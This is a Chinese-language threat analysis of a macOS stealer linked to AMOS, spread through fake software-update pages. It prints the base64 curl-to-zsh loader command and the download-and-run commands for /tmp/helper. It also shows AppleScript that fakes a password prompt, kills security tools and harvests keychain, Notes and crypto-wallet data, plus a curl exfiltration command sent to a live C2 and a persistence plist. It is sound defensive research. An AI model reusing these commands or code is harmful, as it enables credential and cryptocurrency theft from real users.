# [事件] Objective-See剖析仿冒软件更新macOS窃密木马：三重数学混淆AppleScript弹假System Helper密码框、查杀安全工具并横扫256款加密钱包与备忘录案

* **攻击类型**：高危权限诱导 · ClickFix 仿冒更新指令注入、高仿系统密码弹窗钓鱼与在野窃密木马（关联 `AMOS Stealer`）
* **活跃时间与地区**：2026 年 4 月 1 日（Objective-See 客座安全研究员 Pablo Redondo Castro 披露实战取证） · 全球（通过互联网及 Google Ads 广告投毒广泛分发） · 具体感染总数与涉案金额未披露
* **涉事软件与样本**：
  * **恶意家族**：关联 `AMOS Stealer`（Atomic macOS Stealer）系列在野窃密样本
  * **诱饵伪装与投放域**：伪装合法软件更新广告（此前类似 `Squarespace` 域亦曾伪装 `Claude-docs`、`n8n` 更新等工具）；涉及域名 `Mac-force.squarespace.com`、`rvdownloads.com`（载荷 URL `rvdownloads.com/frozenfix/update`）；C2 外传域名 `laislivon.com`（上传接口 `https://laislivon.com/upload`）
  * **端侧落地文件路径**：`/tmp/helper`、`/tmp/update_[0-9]+/`、`/tmp/exfil/`、`/tmp/stolen_data`、`/tmp/archive.tar.gz`、`~/.username`、`~/.pwd`、`~/.marker`、`~/.config/`、`~/.local/`、持久化文件 `~/Library/LaunchAgents/com.apple.mdworker.plist`（内含 `Label`：`com.apple.systemupdate`）
  * **针对查杀的安全工具**：`Little Snitch`、`BlockBlock`、Objective-See `LuLu`（`~/Library/LaunchAgents/com.objective-see.lulu.plist`）；取证主机最终由 Microsoft Defender 拦截阻止持久化完成
  * **窃密目标**：五大主流浏览器（`Google/Chrome`、`BraveSoftware/Brave-Browser`、`Microsoft Edge`、`Opera Software`、`FireFox`）凭据/Cookie/自动填充、`256` 款加密钱包浏览器扩展（`MetaMask`、`Phantom`、`Coinbase Wallet`、`Binance Wallet`、`TerraStation`、`OKX Wallet` 等）、Apple Notes（`NoteStore.sqlite` 与 `Media/`）、Safari/Chrome 钥匙串密码、`~/Desktop` 与 `~/Documents` 文件

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（广告仿冒软件更新与 ClickFix 命令行投毒）

* **行为序列与强迫交互**：
  1. 攻击者在互联网及搜索广告（如 Google Ads）中投放仿真合法软件更新的钓鱼页面（如依托 `Mac-force.squarespace.com` 等站点）。
  2. 页面采用典型 ClickFix 社工诱导方式，诱骗寻找软件更新的 macOS 用户复制并向本机终端粘贴执行一段经过 Base64 编码的 Shell 命令，通过 `curl -LsfSk $(echo '...' | base64 -D) | zsh` 从 `rvdownloads.com` 动态解码拉取后续恶意脚本。
* **真实诱骗原话 / 界面文案**：原文未完整摘录诱导网页前端提示文字，仅还原其诱使受害者复制执行的初始命令载体与关联仿冒主题（如软件更新、过往同类活动中的 `Claude-docs`、`n8n` 更新）。

#### 阶段 2：下载释放二阶段 Helper 与虚拟机环境自检

* **行为序列与强迫交互**：
  1. 初始 `zsh` 管道执行后，脚本继续执行后续 `curl` 请求，从 `rvdownloads.com/frozenfix/update` 下载可执行加载器至 `/tmp/helper`，赋予执行权限（`chmod +x /tmp/helper`）并运行。
  2. `/tmp/helper` 内部解码并依次运行两段采用数组拆分与三重数学加减偏移混淆的 AppleScript 脚本（400 余个变量 `gmeaaapd0` 至 `gmeaaapd434`）。
  3. 第一段 AppleScript 调用 `system_profiler SPMemoryDataType` 与 `SPHardwareDataType` 检测虚拟机及已知分析机序列号指纹（如 `QEMU`、`VMware`、`KVM`、`Chip: Unknown`、`Intel Core 2` 及特定 Mac 序列号）；若命中则返回退出码 `100` 中止运行，否则返回 `0` 进入主窃密流程。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户展示的界面文案。

#### 阶段 3：端内弹出高仿 System Helper 密码框强迫输入并循环校验钥匙串

* **行为序列与强迫交互**：
  1. 第二段主窃密 AppleScript 启动后，立即调用 `display dialog` 在受害者桌面弹出带有系统警告图标的高仿“系统助手安装”密码输入框，隐藏输入字符（`with hidden answer`）并强制点击 `"Continue"` 按钮。
  2. 恶意脚本将受害者输入的口令直接对接 macOS 系统钥匙串进行真实性校验；若密码错误则循环重复弹窗强迫受害者重输，直至获取正确本机管理员/登录密码，随即明文保存至 `~/.pwd` 文件供后续提权窃密使用。
* **真实诱骗原话 / 界面文案**：

> **【高仿 macOS 系统安装助手密码弹窗文案】**
> * 弹窗标题：`"System Helper Installation"`（直译：系统助手安装）
> * 弹窗正文：`"Application wants to install helper"` + 空行 + `"Required Application Helper. Please enter device password to continue."`（直译：应用程序想要安装助手。需要应用程序助手。请输入设备密码以继续。）
> * 确认按钮：`"Continue"`（直译：继续）

#### 阶段 4：查杀本机防护软件、横扫 256 款加密钱包与备忘录、打包外传与持久化驻留

* **行为序列与强迫交互**：
  1. **定向查杀安全工具**：为扫除网络外连监控与行为拦截障碍，恶意脚本强行终止安全进程与卸载防火墙代理，包括 `killall -9 "Little Snitch"`、`killall -9 "BlockBlock"` 及 `launchctl unload ~/Library/LaunchAgents/com.objective-see.lulu.plist`。
  2. **浏览器与 256 款加密钱包横扫**：遍历 `Google/Chrome`、`BraveSoftware/Brave-Browser`、`Microsoft Edge`、`Opera Software` 与 `FireFox` 配置目录，窃取 `Login Data`（登录密码）、`Cookies`、`Web Data`（自动填充）及 `Local Extension Settings` 目录；内嵌硬编码的 `256` 个加密货币钱包扩展 ID 清单（包含 MetaMask、Phantom、Coinbase Wallet、Binance Wallet、TerraStation、OKX Wallet 等），精准收割加密钱包本地加密存储数据。
  3. **Apple Notes 与系统钥匙串窃取**：将 Apple 备忘录数据库 `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite` 及所有媒体附件 `Media/` 完整拷贝至 `/tmp/exfil/`（用于提取用户记录在备忘录中的助记词、密码与 API 密钥）；并利用前序窃取存入 `~/.pwd` 的设备密码，通过 `administrator privileges` 执行 `security find-generic-password -ga 'Safari' -w 2>&1`（进程 IOC 中亦观测到对 `"Chrome"` 执行同类钥匙串读取命令）提取钥匙串明文密码。
  4. **桌面文档搜刮与压缩回传**：扫描 `~/Desktop` 与 `~/Documents` 中体积不超过 30 MB（`30 * 1024 * 1024`）的 `.txt`、`.pdf`、`.doc`、`.docx`、`.xls`、`.xlsx`、`.key`、`.pages`、`.numbers` 文档；将所有窃得数据汇总至 `/tmp/stolen_data`，执行 `tar -czf /tmp/archive.tar.gz *` 打包后通过 `curl -X POST -F 'file=@/tmp/archive.tar.gz' https://laislivon.com/upload` 外传至 C2。
  5. **伪装 Spotlight 进程建立持久化**：写入 `~/Library/LaunchAgents/com.apple.mdworker.plist`（`Label` 设为 `com.apple.systemupdate`，`RunAtLoad` 与 `KeepAlive` 均为 `true`），并将完整混淆后的 AppleScript 内联写入 `osascript -e` 启动参数，随后执行 `launchctl load` 实现每次登录自动复活窃密。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户展示的界面诱骗文案。

---

### 真实样本静态逆向与代码对抗特征

* **初始 ClickFix 投毒命令与二阶段拉取模式**：
```bash
curl -LsfSk $(echo 'aHR0cHM6Ly9ydmRvd25sb2Fkcy5jb20vY3VybC85ZTY0ZTNiMWUwNTQ3YTMxOTU1NDFmODM4MDk5ZmEwMDJjZjc1Y2JjMTI1ZDNiYjkwY2Q5NjQ5ZjhlODVjNjAy'|base64 -D) | zsh
```
```bash
curl -o /tmp/helper rvdownloads.com/frozenfix/update
chmod +x /tmp/helper
/tmp/helper
```

* **三重数学数组字符串混淆算法**：
  * 样本全部字符串均拆分为双整数数组并经 400+ 变量（`gmeaaapd0` ~ `gmeaaapd434`）与 3 个数学解码函数动态还原：
    * `ssooouzowk()`：简单减法解码器
    * `uyvhofylsr()`：加法解码器
    * `ljmhoouy()`：带偏移减法解码器
  * 还原示例（`mutizk`）：`258 - 143 = 115 ('s')`、`281 - 160 = 121 ('y')`、`287 - 172 = 115 ('s')`、`336 - 220 = 116 ('t')`、`285 - 184 = 101 ('e')`、`321 - 212 = 109 ('m')` → `"system"`。

* **AppleScript 虚拟机与硬件指纹检测关键代码**：
```applescript
set memory_check to "system_profiler SPMemoryDataType"
set hardware_check to "system_profiler SPHardwareDataType"
set vm_indicators to {"QEMU", "VMware", "KVM"}
set hardware_indicators to {
    "Z31FHXYQ0J",
    "C07T508TG1J2",
    "C02TM2ZBHX87",
    "Chip: Unknown",
    "Intel Core 2"
}
```

* **高仿系统密码弹窗与安全工具查杀代码片段**：
```applescript
display dialog "Application wants to install helper" & return & return & ¬
"Required Application Helper. Please enter device password to continue." & return ¬
    default answer "" with title "System Helper Installation" ¬
    with icon caution ¬
    buttons {"Continue"} default button 1 ¬
    with hidden answer
```
```applescript
do shell script "killall -9 \"Little Snitch\" 2>/dev/null"
do shell script "killall -9 \"BlockBlock\" 2>/dev/null"
do shell script "launchctl unload ~/Library/LaunchAgents/com.objective-see.lulu.plist 2>/dev/null || true"
```

* **256 款加密钱包扩展、Apple Notes、Safari 钥匙串与 LaunchAgent 持久化代码**：
```applescript
property crypto_wallet_extensions : {
    "nkbihfbeogaeaoehlefnkodbefgpgknn", -- MetaMask
    "bfnaelmomeimhlpmgjnjophhpkkoljpa", -- Phantom
    "hnfanknocfeofbddgcijnmhnfnkdnaad", -- Coinbase Wallet
    "fhbohimaelbohpjbbldcngcnapndodjp", -- Binance Wallet
    "aiifbnbfobpmeekipheeijimdpnlpgpp", -- TerraStation
    "ejbalbakoplchlghecdalmeeeajnimhm", -- MetaMask (duplicate ID)
    "mcohilncbfahbmgdjkbpemcciiolgcge"  -- OKX Wallet
    -- ... 共 256 个扩展 ID
}

set notes_db to "~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite"
set notes_media to "~/Library/Group Containers/group.com.apple.notes/Media/"
do shell script "cp -r " & quoted form of notes_db & " /tmp/exfil/"
do shell script "cp -r " & quoted form of notes_media & " /tmp/exfil/"

set safari_password_cmd to "security find-generic-password -ga 'Safari' -w 2>&1"
do shell script safari_password_cmd with administrator privileges
```
```xml
<!-- ~/Library/LaunchAgents/com.apple.mdworker.plist -->
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.systemupdate</string>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
    <key>ProgramArguments</key>
    <array>
        <string>/bin/sh</string>
        <string>-c</string>
        <string>osascript -e '[ENTIRE MALWARE SCRIPT INLINE]'</string>
    </array>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
</dict>
</plist>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Catching macOS Stealers in the Wild - Objective-See's Blog](https://objective-see.org/blog/blog_0x88.html)
